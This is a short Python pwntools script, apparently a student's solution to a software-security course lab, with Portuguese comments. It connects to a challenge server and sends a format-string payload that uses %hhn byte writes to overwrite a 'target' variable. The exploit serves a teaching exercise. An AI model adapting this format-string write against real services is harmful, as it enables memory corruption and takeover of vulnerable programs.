from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25196

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/06_write_big_number")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg  = p32(target_address + 0) + p32(target_address + 1) + p32(target_address + 2) + p32(target_address + 3)   # 16 bytes → posições 7,8,9,10

msg += b'%157x' + b'%9$hhn'   # pad 157 → escreve 173 na posição 9
msg += b'%17x' + b'%8$hhn'   # pad 17  → escreve 190 na posição 8
msg += b'%32x' + b'%10$hhn'  # pad 32  → escreve 222 na posição 10
msg += b'%17x' + b'%7$hhn'   # pad 17  → escreve 239 na posição 7

s.sendline(msg)
resposta = s.recvall()

print(resposta)